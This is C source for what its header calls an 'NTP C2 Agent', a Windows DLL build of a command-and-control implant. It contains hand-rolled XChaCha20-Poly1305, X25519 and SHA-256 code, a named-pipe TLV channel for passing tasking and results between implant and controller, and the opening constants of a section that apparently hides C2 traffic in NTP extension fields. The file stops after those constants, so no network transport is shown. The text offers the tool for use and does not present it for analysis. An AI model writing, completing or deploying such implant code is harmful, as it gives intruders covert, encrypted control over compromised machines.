/*
 * NTP C2 Agent — Windows x86 DLL version.
 * Same logic as the x64 PIC shellcode but as a standard DLL
 * with direct Windows API imports (handles relocations natively).
 */

#include <winsock2.h>
#include <windows.h>
#include <bcrypt.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "bcrypt.lib")

/* ================================================================
 * Random bytes helper
 * ================================================================ */

static void sc_random_bytes(uint8_t *buf, uint32_t len) {
    BCryptGenRandom(NULL, buf, len, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
}

/* ================================================================
 * Crypto: ChaCha20, Poly1305, XChaCha20-Poly1305, X25519
 * (pure math, no OS calls)
 * ================================================================ */

static inline uint32_t load32_le(const uint8_t *p) {
    return (uint32_t)p[0] | ((uint32_t)p[1]<<8) | ((uint32_t)p[2]<<16) | ((uint32_t)p[3]<<24);
}

static inline void store32_le(uint8_t *p, uint32_t v) {
    p[0]=(uint8_t)v; p[1]=(uint8_t)(v>>8); p[2]=(uint8_t)(v>>16); p[3]=(uint8_t)(v>>24);
}

static inline uint64_t load64_le(const uint8_t *p) {
    return (uint64_t)load32_le(p) | ((uint64_t)load32_le(p+4) << 32);
}

static inline void store64_le(uint8_t *p, uint64_t v) {
    store32_le(p, (uint32_t)v);
    store32_le(p+4, (uint32_t)(v>>32));
}

static inline uint32_t rotl32(uint32_t x, int n) { return (x << n) | (x >> (32-n)); }

static void mem_zero(void *p, size_t n) {
    volatile uint8_t *q = (volatile uint8_t *)p;
    while (n--) *q++ = 0;
}

static int mem_eq(const uint8_t *a, const uint8_t *b, size_t n) {
    uint8_t d = 0;
    for (size_t i = 0; i < n; i++) d |= a[i] ^ b[i];
    return (int)(1 & ((d - 1) >> 8));
}

/* -- ChaCha20 -- */

#define QR(a,b,c,d) do { \
    a += b; d ^= a; d = rotl32(d,16); \
    c += d; b ^= c; b = rotl32(b,12); \
    a += b; d ^= a; d = rotl32(d, 8); \
    c += d; b ^= c; b = rotl32(b, 7); \
} while(0)

static void chacha20_block(uint32_t out[16], const uint32_t in[16]) {
    int i;
    for (i = 0; i < 16; i++) out[i] = in[i];
    for (i = 0; i < 10; i++) {
        QR(out[0],out[4],out[ 8],out[12]);
        QR(out[1],out[5],out[ 9],out[13]);
        QR(out[2],out[6],out[10],out[14]);
        QR(out[3],out[7],out[11],out[15]);
        QR(out[0],out[5],out[10],out[15]);
        QR(out[1],out[6],out[11],out[12]);
        QR(out[2],out[7],out[ 8],out[13]);
        QR(out[3],out[4],out[ 9],out[14]);
    }
    for (i = 0; i < 16; i++) out[i] += in[i];
}

static void chacha20_encrypt(const uint8_t key[32], const uint8_t nonce[12],
                      uint32_t counter, const uint8_t *in, uint8_t *out, size_t len) {
    uint32_t state[16], block[16];
    state[0] = 0x61707865; state[1] = 0x3320646e;
    state[2] = 0x79622d32; state[3] = 0x6b206574;
    for (int i = 0; i < 8; i++) state[4+i] = load32_le(key + 4*i);
    state[12] = counter;
    state[13] = load32_le(nonce);
    state[14] = load32_le(nonce+4);
    state[15] = load32_le(nonce+8);

    size_t off = 0;
    while (off < len) {
        chacha20_block(block, state);
        size_t take = (len - off < 64) ? (len - off) : 64;
        uint8_t *kb = (uint8_t *)block;
        for (size_t i = 0; i < take; i++) out[off+i] = in[off+i] ^ kb[i];
        off += take;
        state[12]++;
    }
    mem_zero(state, sizeof(state));
    mem_zero(block, sizeof(block));
}

static void hchacha20(const uint8_t key[32], const uint8_t nonce[16], uint8_t subkey[32]) {
    uint32_t st[16], out[16];
    st[0] = 0x61707865; st[1] = 0x3320646e;
    st[2] = 0x79622d32; st[3] = 0x6b206574;
    for (int i = 0; i < 8; i++) st[4+i] = load32_le(key + 4*i);
    for (int i = 0; i < 4; i++) st[12+i] = load32_le(nonce + 4*i);

    for (int i = 0; i < 16; i++) out[i] = st[i];
    for (int i = 0; i < 10; i++) {
        QR(out[0],out[4],out[ 8],out[12]);
        QR(out[1],out[5],out[ 9],out[13]);
        QR(out[2],out[6],out[10],out[14]);
        QR(out[3],out[7],out[11],out[15]);
        QR(out[0],out[5],out[10],out[15]);
        QR(out[1],out[6],out[11],out[12]);
        QR(out[2],out[7],out[ 8],out[13]);
        QR(out[3],out[4],out[ 9],out[14]);
    }
    store32_le(subkey,    out[0]);
    store32_le(subkey+4,  out[1]);
    store32_le(subkey+8,  out[2]);
    store32_le(subkey+12, out[3]);
    store32_le(subkey+16, out[12]);
    store32_le(subkey+20, out[13]);
    store32_le(subkey+24, out[14]);
    store32_le(subkey+28, out[15]);
    mem_zero(st, sizeof(st));
    mem_zero(out, sizeof(out));
}

/* -- Poly1305 -- */

static void poly1305_mac(const uint8_t *msg, size_t len,
                  const uint8_t key[32], uint8_t tag[16]) {
    uint64_t r0 = load64_le(key)   & 0x0ffffffc0fffffff;
    uint64_t r1 = load64_le(key+8) & 0x0ffffffc0ffffffc;

    uint32_t rr0 = (uint32_t)(r0) & 0x3ffffff;
    uint32_t rr1 = (uint32_t)(r0 >> 26) & 0x3ffffff;
    uint32_t rr2 = (uint32_t)((r0 >> 52) | (r1 << 12)) & 0x3ffffff;
    uint32_t rr3 = (uint32_t)(r1 >> 14) & 0x3ffffff;
    uint32_t rr4 = (uint32_t)(r1 >> 40);

    uint32_t s1 = rr1 * 5, s2 = rr2 * 5, s3 = rr3 * 5, s4 = rr4 * 5;

    uint32_t h0=0, h1=0, h2=0, h3=0, h4=0;
    uint64_t d0, d1, d2, d3, d4;

    while (len > 0) {
        uint8_t block[17];
        size_t blen = (len < 16) ? len : 16;
        for (size_t i = 0; i < blen; i++) block[i] = msg[i];
        block[blen] = 1;
        for (size_t i = blen+1; i < 17; i++) block[i] = 0;

        uint64_t t0 = load64_le(block);
        uint64_t t1 = load64_le(block+8);
        uint8_t hibit = block[16];

        h0 += (uint32_t)(t0) & 0x3ffffff;
        h1 += (uint32_t)(t0 >> 26) & 0x3ffffff;
        h2 += (uint32_t)((t0 >> 52) | (t1 << 12)) & 0x3ffffff;
        h3 += (uint32_t)(t1 >> 14) & 0x3ffffff;
        h4 += (uint32_t)(t1 >> 40) | ((uint32_t)hibit << 24);

        d0 = (uint64_t)h0*rr0 + (uint64_t)h1*s4 + (uint64_t)h2*s3 + (uint64_t)h3*s2 + (uint64_t)h4*s1;
        d1 = (uint64_t)h0*rr1 + (uint64_t)h1*rr0 + (uint64_t)h2*s4 + (uint64_t)h3*s3 + (uint64_t)h4*s2;
        d2 = (uint64_t)h0*rr2 + (uint64_t)h1*rr1 + (uint64_t)h2*rr0 + (uint64_t)h3*s4 + (uint64_t)h4*s3;
        d3 = (uint64_t)h0*rr3 + (uint64_t)h1*rr2 + (uint64_t)h2*rr1 + (uint64_t)h3*rr0 + (uint64_t)h4*s4;
        d4 = (uint64_t)h0*rr4 + (uint64_t)h1*rr3 + (uint64_t)h2*rr2 + (uint64_t)h3*rr1 + (uint64_t)h4*rr0;

        uint32_t c;
        c = (uint32_t)(d0 >> 26); h0 = (uint32_t)d0 & 0x3ffffff; d1 += c;
        c = (uint32_t)(d1 >> 26); h1 = (uint32_t)d1 & 0x3ffffff; d2 += c;
        c = (uint32_t)(d2 >> 26); h2 = (uint32_t)d2 & 0x3ffffff; d3 += c;
        c = (uint32_t)(d3 >> 26); h3 = (uint32_t)d3 & 0x3ffffff; d4 += c;
        c = (uint32_t)(d4 >> 26); h4 = (uint32_t)d4 & 0x3ffffff; h0 += c * 5;
        c = h0 >> 26; h0 &= 0x3ffffff; h1 += c;

        msg += blen;
        len -= blen;
    }

    uint32_t c;
    c = h1 >> 26; h1 &= 0x3ffffff; h2 += c;
    c = h2 >> 26; h2 &= 0x3ffffff; h3 += c;
    c = h3 >> 26; h3 &= 0x3ffffff; h4 += c;
    c = h4 >> 26; h4 &= 0x3ffffff; h0 += c * 5;
    c = h0 >> 26; h0 &= 0x3ffffff; h1 += c;

    uint32_t g0 = h0+5; c = g0>>26; g0 &= 0x3ffffff;
    uint32_t g1 = h1+c; c = g1>>26; g1 &= 0x3ffffff;
    uint32_t g2 = h2+c; c = g2>>26; g2 &= 0x3ffffff;
    uint32_t g3 = h3+c; c = g3>>26; g3 &= 0x3ffffff;
    uint32_t g4 = h4+c-(1<<26);

    uint32_t mask = (g4 >> 31) - 1;
    g0 &= mask; g1 &= mask; g2 &= mask; g3 &= mask; g4 &= mask;
    mask = ~mask;
    h0 = (h0&mask)|g0; h1 = (h1&mask)|g1; h2 = (h2&mask)|g2; h3 = (h3&mask)|g3; h4 = (h4&mask)|g4;

    uint64_t hh0 = (uint64_t)h0 | ((uint64_t)h1 << 26) | ((uint64_t)h2 << 52);
    uint64_t hh1 = (h2 >> 12) | ((uint64_t)h3 << 14) | ((uint64_t)h4 << 40);

    uint64_t s0 = load64_le(key+16);
    uint64_t ss1 = load64_le(key+24);
    hh0 += s0;
    hh1 += ss1 + (hh0 < s0 ? 1 : 0);

    store64_le(tag, hh0);
    store64_le(tag+8, hh1);
}

/* -- XChaCha20-Poly1305 AEAD -- */

static int xchacha20_poly1305_encrypt(
    const uint8_t key[32], const uint8_t nonce[24],
    const uint8_t *aad, size_t aad_len,
    const uint8_t *plaintext, size_t pt_len,
    uint8_t *ciphertext, uint8_t tag[16])
{
    uint8_t subkey[32];
    hchacha20(key, nonce, subkey);

    uint8_t sub_nonce[12];
    mem_zero(sub_nonce, 4);
    for (int i = 0; i < 8; i++) sub_nonce[4+i] = nonce[16+i];

    uint8_t poly_key[64];
    uint8_t zeros[64];
    mem_zero(zeros, 64);
    chacha20_encrypt(subkey, sub_nonce, 0, zeros, poly_key, 64);

    chacha20_encrypt(subkey, sub_nonce, 1, plaintext, ciphertext, pt_len);

    size_t aad_padded = aad_len + ((16 - (aad_len & 15)) & 15);
    size_t ct_padded = pt_len + ((16 - (pt_len & 15)) & 15);
    size_t mac_input_len = aad_padded + ct_padded + 16;

    uint8_t mac_input[2500];
    if (mac_input_len > sizeof(mac_input)) return -1;

    mem_zero(mac_input, mac_input_len);
    for (size_t i = 0; i < aad_len; i++) mac_input[i] = aad[i];
    for (size_t i = 0; i < pt_len; i++) mac_input[aad_padded + i] = ciphertext[i];
    store64_le(mac_input + aad_padded + ct_padded, (uint64_t)aad_len);
    store64_le(mac_input + aad_padded + ct_padded + 8, (uint64_t)pt_len);

    poly1305_mac(mac_input, mac_input_len, poly_key, tag);

    mem_zero(subkey, 32);
    mem_zero(poly_key, 64);
    return 0;
}

static int xchacha20_poly1305_decrypt(
    const uint8_t key[32], const uint8_t nonce[24],
    const uint8_t *aad, size_t aad_len,
    const uint8_t *ciphertext, size_t ct_len,
    const uint8_t tag[16], uint8_t *plaintext)
{
    uint8_t subkey[32];
    hchacha20(key, nonce, subkey);

    uint8_t sub_nonce[12];
    mem_zero(sub_nonce, 4);
    for (int i = 0; i < 8; i++) sub_nonce[4+i] = nonce[16+i];

    uint8_t poly_key[64];
    uint8_t zeros[64];
    mem_zero(zeros, 64);
    chacha20_encrypt(subkey, sub_nonce, 0, zeros, poly_key, 64);

    size_t aad_padded = aad_len + ((16 - (aad_len & 15)) & 15);
    size_t ct_padded = ct_len + ((16 - (ct_len & 15)) & 15);
    size_t mac_input_len = aad_padded + ct_padded + 16;

    uint8_t mac_input[2500];
    if (mac_input_len > sizeof(mac_input)) return -1;

    mem_zero(mac_input, mac_input_len);
    for (size_t i = 0; i < aad_len; i++) mac_input[i] = aad[i];
    for (size_t i = 0; i < ct_len; i++) mac_input[aad_padded + i] = ciphertext[i];
    store64_le(mac_input + aad_padded + ct_padded, (uint64_t)aad_len);
    store64_le(mac_input + aad_padded + ct_padded + 8, (uint64_t)ct_len);

    uint8_t computed_tag[16];
    poly1305_mac(mac_input, mac_input_len, poly_key, computed_tag);

    if (!mem_eq(computed_tag, tag, 16)) {
        mem_zero(subkey, 32);
        mem_zero(poly_key, 64);
        return -1;
    }

    chacha20_encrypt(subkey, sub_nonce, 1, ciphertext, plaintext, ct_len);

    mem_zero(subkey, 32);
    mem_zero(poly_key, 64);
    return 0;
}

/* -- X25519 (Curve25519) — TweetNaCl style -- */

typedef int64_t gf[16];

static void gf_set(gf o, int64_t v) {
    for (int i = 0; i < 16; i++) o[i] = 0;
    o[0] = v;
}

static void gf_cpy(gf o, const gf a) {
    for (int i = 0; i < 16; i++) o[i] = a[i];
}

static void gf_add(gf o, const gf a, const gf b) {
    for (int i = 0; i < 16; i++) o[i] = a[i] + b[i];
}

static void gf_sub(gf o, const gf a, const gf b) {
    for (int i = 0; i < 16; i++) o[i] = a[i] - b[i];
}

static void gf_car25519(gf o) {
    int64_t c;
    for (int i = 0; i < 16; i++) {
        o[i] += (1LL << 16);
        c = o[i] >> 16;
        o[(i+1)*(i<15)] += c - 1 + 37*(c-1)*(i==15);
        o[i] -= c << 16;
    }
}

static void gf_mul(gf o, const gf a, const gf b) {
    int64_t t[31];
    for (int i = 0; i < 31; i++) t[i] = 0;
    for (int i = 0; i < 16; i++)
        for (int j = 0; j < 16; j++)
            t[i+j] += a[i] * b[j];
    for (int i = 0; i < 15; i++) t[i] += 38 * t[i+16];
    for (int i = 0; i < 16; i++) o[i] = t[i];
    gf_car25519(o);
    gf_car25519(o);
}

static void gf_sq(gf o, const gf a) { gf_mul(o, a, a); }

static void gf_inv(gf o, const gf a) {
    gf c;
    gf_cpy(c, a);
    for (int i = 253; i >= 0; i--) {
        gf_sq(c, c);
        if (i != 2 && i != 4) gf_mul(c, c, a);
    }
    gf_cpy(o, c);
}

static void gf_pack(uint8_t out[32], const gf n) {
    gf m, t;
    gf_cpy(t, n);
    gf_car25519(t); gf_car25519(t); gf_car25519(t);
    for (int j = 0; j < 2; j++) {
        m[0] = t[0] - 0xffed;
        for (int i = 1; i < 15; i++) {
            m[i] = t[i] - 0xffff - ((m[i-1] >> 16) & 1);
            m[i-1] &= 0xffff;
        }
        m[15] = t[15] - 0x7fff - ((m[14] >> 16) & 1);
        int64_t b = (m[15] >> 16) & 1;
        m[14] &= 0xffff;
        for (int i = 0; i < 16; i++)
            t[i] = t[i] * b + m[i] * (1 - b);
    }
    for (int i = 0; i < 16; i++) {
        out[2*i] = (uint8_t)(t[i] & 0xff);
        out[2*i+1] = (uint8_t)(t[i] >> 8);
    }
}

static void gf_unpack(gf o, const uint8_t n[32]) {
    for (int i = 0; i < 16; i++)
        o[i] = (int64_t)n[2*i] + ((int64_t)n[2*i+1] << 8);
    o[15] &= 0x7fff;
}

static void gf_cswap(gf p, gf q, int64_t b) {
    b = -b;
    for (int i = 0; i < 16; i++) {
        int64_t t = b & (p[i] ^ q[i]);
        p[i] ^= t;
        q[i] ^= t;
    }
}

static const gf _121665 = {0xDB41, 1};

static void x25519_scalarmult(uint8_t out[32], const uint8_t scalar[32], const uint8_t point[32]) {
    uint8_t z[32];
    int64_t r;
    gf a, b, c, d, e, f, bp, t;

    for (int i = 0; i < 31; i++) z[i] = scalar[i];
    z[31] = (scalar[31] & 127) | 64;
    z[0] = scalar[0] & 248;

    gf_unpack(bp, point);
    for (int i = 0; i < 16; i++) {
        b[i] = bp[i];
        d[i] = a[i] = c[i] = 0;
    }
    a[0] = d[0] = 1;

    for (int i = 254; i >= 0; --i) {
        r = (z[i >> 3] >> (i & 7)) & 1;
        gf_cswap(a, b, r);
        gf_cswap(c, d, r);
        gf_add(e, a, c);
        gf_sub(a, a, c);
        gf_add(c, b, d);
        gf_sub(b, b, d);
        gf_sq(d, e);
        gf_sq(f, a);
        gf_mul(a, c, a);
        gf_mul(c, b, e);
        gf_add(e, a, c);
        gf_sub(a, a, c);
        gf_sq(b, a);
        gf_sub(c, d, f);
        gf_mul(a, c, _121665);
        gf_add(a, a, d);
        gf_mul(c, c, a);
        gf_mul(a, d, f);
        gf_mul(d, b, bp);
        gf_sq(b, e);
        gf_cswap(a, b, r);
        gf_cswap(c, d, r);
    }

    gf_inv(t, c);
    gf_mul(a, a, t);
    gf_pack(out, a);
}

static void x25519_scalarmult_base(uint8_t out[32], const uint8_t scalar[32]) {
    uint8_t base[32];
    mem_zero(base, 32);
    base[0] = 9;
    x25519_scalarmult(out, scalar, base);
}

/* ================================================================
 * Pipe IPC
 * ================================================================ */

#define PIPE_TLV_METADATA_REQUEST    0x21
#define PIPE_TLV_RESULT_REQUEST      0x22
#define PIPE_TLV_SERVER_DATA         0x23
#define PIPE_TLV_LISTENER_NEW_CONF   0x20
#define PIPE_TLV_IS_IT_REQUEST       0x01
#define PIPE_TLV_SEQUENCE            0x02
#define PIPE_TLV_DATA                0x04

typedef struct {
    HANDLE pipe_handle;
    char   pipe_path[256];
    uint32_t seq_counter;
} pipe_ctx_t;

static uint32_t tlv_size(uint32_t data_len) {
    return 1 + 4 + data_len;
}

static uint32_t tlv_write(uint8_t *buf, uint8_t type, const void *data, uint32_t data_len) {
    buf[0] = type;
    memcpy(buf + 1, &data_len, 4);
    if (data && data_len > 0)
        memcpy(buf + 5, data, data_len);
    return 5 + data_len;
}

static uint32_t tlv_write_parent(uint8_t *buf, uint8_t type,
                                  const uint8_t *children, uint32_t children_len) {
    buf[0] = type | 0x80;
    memcpy(buf + 1, &children_len, 4);
    if (children && children_len > 0)
        memcpy(buf + 5, children, children_len);
    return 5 + children_len;
}

static int tlv_find_child(const uint8_t *data, uint32_t data_len,
                           uint8_t type, const uint8_t **out_data, uint32_t *out_len) {
    uint32_t offset = 0;
    if (data_len > 5) {
        uint32_t parent_len;
        memcpy(&parent_len, data + 1, 4);
        if (parent_len + 5 == data_len) {
            data += 5;
            data_len = parent_len;
        }
    }
    while (offset + 5 <= data_len) {
        uint8_t t = data[offset];
        uint32_t len;
        memcpy(&len, data + offset + 1, 4);
        if (offset + 5 + len > data_len) break;
        if (t == type) {
            *out_data = data + offset + 5;
            *out_len = len;
            return 0;
        }
        offset += 5 + len;
    }
    return -1;
}

static int pipe_connect(pipe_ctx_t *ctx, const char *pipe_name, int timeout_ms) {
    memset(ctx, 0, sizeof(*ctx));
    ctx->pipe_handle = INVALID_HANDLE_VALUE;

    const char prefix[] = "\\\\.\\pipe\\";
    size_t prefix_len = sizeof(prefix) - 1;
    size_t name_len = strlen(pipe_name);
    if (prefix_len + name_len >= sizeof(ctx->pipe_path))
        return -1;
    memcpy(ctx->pipe_path, prefix, prefix_len);
    memcpy(ctx->pipe_path + prefix_len, pipe_name, name_len);
    ctx->pipe_path[prefix_len + name_len] = '\0';

    WaitNamedPipeA(ctx->pipe_path, (DWORD)timeout_ms);

    ctx->pipe_handle = CreateFileA(
        ctx->pipe_path,
        GENERIC_READ | GENERIC_WRITE,
        0, NULL, OPEN_EXISTING, 0, NULL);

    if (ctx->pipe_handle == INVALID_HANDLE_VALUE)
        return -1;
    return 0;
}

static void pipe_close(pipe_ctx_t *ctx) {
    if (ctx->pipe_handle != INVALID_HANDLE_VALUE) {
        CloseHandle(ctx->pipe_handle);
        ctx->pipe_handle = INVALID_HANDLE_VALUE;
    }
}

static int pipe_read_exact(pipe_ctx_t *ctx, uint8_t *buf, uint32_t count) {
    uint32_t total = 0;
    while (total < count) {
        DWORD nread = 0;
        if (!ReadFile(ctx->pipe_handle, buf + total, count - total, &nread, NULL))
            return -1;
        if (nread == 0) return -1;
        total += nread;
    }
    return 0;
}

static int pipe_read_msg(pipe_ctx_t *ctx, uint8_t **out_data, uint32_t *out_len) {
    uint32_t msg_len = 0;
    if (pipe_read_exact(ctx, (uint8_t *)&msg_len, 4) != 0)
        return -1;
    if (msg_len == 0) {
        *out_data = NULL;
        *out_len = 0;
        return 0;
    }
    uint8_t *buf = (uint8_t *)malloc(msg_len);
    if (!buf) return -1;
    if (pipe_read_exact(ctx, buf, msg_len) != 0) {
        free(buf);
        return -1;
    }
    *out_data = buf;
    *out_len = msg_len;
    return 0;
}

static int pipe_write_msg(pipe_ctx_t *ctx, const uint8_t *data, uint32_t len) {
    DWORD nwritten = 0;
    if (!WriteFile(ctx->pipe_handle, &len, 4, &nwritten, NULL) || nwritten != 4)
        return -1;
    if (len > 0) {
        uint32_t total = 0;
        while (total < len) {
            nwritten = 0;
            if (!WriteFile(ctx->pipe_handle, data + total, len - total, &nwritten, NULL))
                return -1;
            if (nwritten == 0) return -1;
            total += nwritten;
        }
    }
    return 0;
}

static int pipe_read_initial_config(pipe_ctx_t *ctx, uint8_t **out_config, uint32_t *out_len) {
    return pipe_read_msg(ctx, out_config, out_len);
}

static int pipe_request_metadata(pipe_ctx_t *ctx, uint8_t **out_metadata, uint32_t *out_len) {
    uint8_t children[64];
    uint32_t off = 0;
    uint8_t yes_val = 0x01;
    off += tlv_write(children + off, PIPE_TLV_IS_IT_REQUEST, &yes_val, 1);
    off += tlv_write(children + off, PIPE_TLV_SEQUENCE, &ctx->seq_counter, 4);

    uint8_t msg[128];
    uint32_t msg_len = tlv_write_parent(msg, PIPE_TLV_METADATA_REQUEST, children, off);

    if (pipe_write_msg(ctx, msg, msg_len) != 0)
        return -1;
    ctx->seq_counter++;

    uint8_t *response = NULL;
    uint32_t resp_len = 0;
    if (pipe_read_msg(ctx, &response, &resp_len) != 0)
        return -1;

    const uint8_t *data_ptr = NULL;
    uint32_t data_len = 0;
    if (tlv_find_child(response, resp_len, PIPE_TLV_DATA, &data_ptr, &data_len) == 0 && data_len > 0) {
        uint8_t *result = (uint8_t *)malloc(data_len);
        if (!result) { free(response); return -1; }
        memcpy(result, data_ptr, data_len);
        *out_metadata = result;
        *out_len = data_len;
    } else {
        *out_metadata = NULL;
        *out_len = 0;
    }
    free(response);
    return 0;
}

static int pipe_request_result(pipe_ctx_t *ctx, uint8_t **out_result, uint32_t *out_len) {
    uint8_t children[64];
    uint32_t off = 0;
    uint8_t yes_val = 0x01;
    off += tlv_write(children + off, PIPE_TLV_IS_IT_REQUEST, &yes_val, 1);
    off += tlv_write(children + off, PIPE_TLV_SEQUENCE, &ctx->seq_counter, 4);

    uint8_t msg[128];
    uint32_t msg_len = tlv_write_parent(msg, PIPE_TLV_RESULT_REQUEST, children, off);

    if (pipe_write_msg(ctx, msg, msg_len) != 0)
        return -1;
    ctx->seq_counter++;

    uint8_t *response = NULL;
    uint32_t resp_len = 0;
    if (pipe_read_msg(ctx, &response, &resp_len) != 0)
        return -1;

    const uint8_t *data_ptr = NULL;
    uint32_t data_len = 0;
    if (tlv_find_child(response, resp_len, PIPE_TLV_DATA, &data_ptr, &data_len) == 0 && data_len > 0) {
        uint8_t *result = (uint8_t *)malloc(data_len);
        if (!result) { free(response); return -1; }
        memcpy(result, data_ptr, data_len);
        *out_result = result;
        *out_len = data_len;
    } else {
        *out_result = NULL;
        *out_len = 0;
    }
    free(response);
    return 0;
}

static int pipe_read_response_by_seq(pipe_ctx_t *ctx, uint32_t expected_seq,
                               uint8_t **out_data, uint32_t *out_len,
                               int timeout_ms) {
    *out_data = NULL;
    *out_len = 0;

    DWORD start = GetTickCount();
    while (1) {
        DWORD elapsed = GetTickCount() - start;
        if (elapsed >= (DWORD)timeout_ms)
            return 1;

        DWORD bytes_avail = 0;
        if (!PeekNamedPipe(ctx->pipe_handle, NULL, 0, NULL, &bytes_avail, NULL))
            return -1;

        if (bytes_avail == 0) {
            Sleep(50);
            continue;
        }

        uint8_t *msg = NULL;
        uint32_t msg_len = 0;
        if (pipe_read_msg(ctx, &msg, &msg_len) != 0)
            return -1;
        if (!msg || msg_len == 0)
            continue;

        uint32_t inner_off = 0;
        uint32_t inner_len = msg_len;
        if (inner_len > 5 && (msg[0] & 0x80)) {
            uint32_t plen;
            memcpy(&plen, msg + 1, 4);
            if (plen + 5 <= inner_len) {
                inner_off = 5;
                inner_len = plen;
            }
        }

        uint32_t found_seq = 0xFFFFFFFF;
        uint8_t is_request = 0xFF;
        uint32_t scan = inner_off;
        while (scan + 5 <= inner_off + inner_len) {
            uint8_t t = msg[scan];
            uint32_t tlen;
            memcpy(&tlen, msg + scan + 1, 4);
            if (scan + 5 + tlen > inner_off + inner_len) break;
            if (t == PIPE_TLV_SEQUENCE && tlen == 4) {
                memcpy(&found_seq, msg + scan + 5, 4);
            }
            if (t == PIPE_TLV_IS_IT_REQUEST && tlen >= 1) {
                is_request = msg[scan + 5];
            }
            scan += 5 + tlen;
        }

        if (is_request == 0x01) {
            const uint8_t *chk_ptr = NULL;
            uint32_t chk_len = 0;
            if (tlv_find_child(msg, msg_len, PIPE_TLV_DATA, &chk_ptr, &chk_len) != 0 || chk_len == 0) {
                free(msg);
                continue;
            }
        }

        if (found_seq == expected_seq) {
            const uint8_t *data_ptr = NULL;
            uint32_t data_len = 0;
            if (tlv_find_child(msg, msg_len, PIPE_TLV_DATA, &data_ptr, &data_len) == 0 && data_len > 0) {
                uint8_t *result = (uint8_t *)malloc(data_len);
                if (result) {
                    memcpy(result, data_ptr, data_len);
                    *out_data = result;
                    *out_len = data_len;
                }
            }
            free(msg);
            return 0;
        }
        free(msg);
    }
}

static int pipe_request_metadata_timed(pipe_ctx_t *ctx, uint8_t **out_metadata, uint32_t *out_len, int timeout_ms) {
    uint32_t seq = ctx->seq_counter;
    uint8_t children[64];
    uint32_t off = 0;
    uint8_t yes_val = 0x01;
    off += tlv_write(children + off, PIPE_TLV_IS_IT_REQUEST, &yes_val, 1);
    off += tlv_write(children + off, PIPE_TLV_SEQUENCE, &ctx->seq_counter, 4);

    uint8_t msg[128];
    uint32_t msg_len = tlv_write_parent(msg, PIPE_TLV_METADATA_REQUEST, children, off);

    if (pipe_write_msg(ctx, msg, msg_len) != 0)
        return -1;
    ctx->seq_counter++;

    return pipe_read_response_by_seq(ctx, seq, out_metadata, out_len, timeout_ms);
}

static int pipe_deliver_server_data(pipe_ctx_t *ctx, const uint8_t *data, uint32_t len) {
    uint32_t msg_size = 5 + len;
    uint8_t *msg = (uint8_t *)malloc(msg_size);
    if (!msg) return -1;

    msg[0] = PIPE_TLV_SERVER_DATA;
    memcpy(msg + 1, &len, 4);
    if (len > 0)
        memcpy(msg + 5, data, len);

    int ret = pipe_write_msg(ctx, msg, msg_size);
    free(msg);
    return ret;
}

/* ================================================================
 * SHA-256 (for PSK key derivation)
 * ================================================================ */

static const uint32_t sha_k[64] = {
    0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
    0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
    0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
    0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
    0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
    0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
    0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
    0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
};

#define RR(x,n) (((x)>>(n))|((x)<<(32-(n))))

static void sha256(const uint8_t *data, size_t len, uint8_t out[32]) {
    uint32_t h[8] = {0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,
                     0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19};
    size_t pad_len = ((len + 8) / 64 + 1) * 64;
    uint8_t *msg = (uint8_t*)malloc(pad_len);
    if (!msg) return;
    memset(msg, 0, pad_len);
    memcpy(msg, data, len);
    msg[len] = 0x80;
    uint64_t bits = (uint64_t)len * 8;
    for (int i = 0; i < 8; i++) msg[pad_len-1-i] = (uint8_t)(bits >> (i*8));
    for (size_t off = 0; off < pad_len; off += 64) {
        uint32_t w[64];
        for (int i = 0; i < 16; i++)
            w[i] = ((uint32_t)msg[off+i*4]<<24)|((uint32_t)msg[off+i*4+1]<<16)|
                    ((uint32_t)msg[off+i*4+2]<<8)|msg[off+i*4+3];
        for (int i = 16; i < 64; i++) {
            uint32_t s0 = RR(w[i-15],7)^RR(w[i-15],18)^(w[i-15]>>3);
            uint32_t s1 = RR(w[i-2],17)^RR(w[i-2],19)^(w[i-2]>>10);
            w[i] = w[i-16]+s0+w[i-7]+s1;
        }
        uint32_t a=h[0],b=h[1],c=h[2],d=h[3],e=h[4],f=h[5],g=h[6],hh=h[7];
        for (int i = 0; i < 64; i++) {
            uint32_t S1=RR(e,6)^RR(e,11)^RR(e,25);
            uint32_t ch=(e&f)^((~e)&g);
            uint32_t t1=hh+S1+ch+sha_k[i]+w[i];
            uint32_t S0=RR(a,2)^RR(a,13)^RR(a,22);
            uint32_t maj=(a&b)^(a&c)^(b&c);
            uint32_t t2=S0+maj;
            hh=g;g=f;f=e;e=d+t1;d=c;c=b;b=a;a=t1+t2;
        }
        h[0]+=a;h[1]+=b;h[2]+=c;h[3]+=d;h[4]+=e;h[5]+=f;h[6]+=g;h[7]+=hh;
    }
    free(msg);
    for (int i = 0; i < 8; i++) {
        out[i*4]=(h[i]>>24)&0xff; out[i*4+1]=(h[i]>>16)&0xff;
        out[i*4+2]=(h[i]>>8)&0xff; out[i*4+3]=h[i]&0xff;
    }
}

/* ================================================================
 * NTP Protocol
 * ================================================================ */

#define NTP_HEADER_SIZE   48
#define EXT_TYPE_NTS      0x0304
#define SESSION_TOKEN_LEN 4
#define AEAD_NONCE_SIZE   24
#define AEAD_TAG_SIZE     16

#define CHUNK_HDR_SIZE    7
#define MAX_EXT_BODY      1200
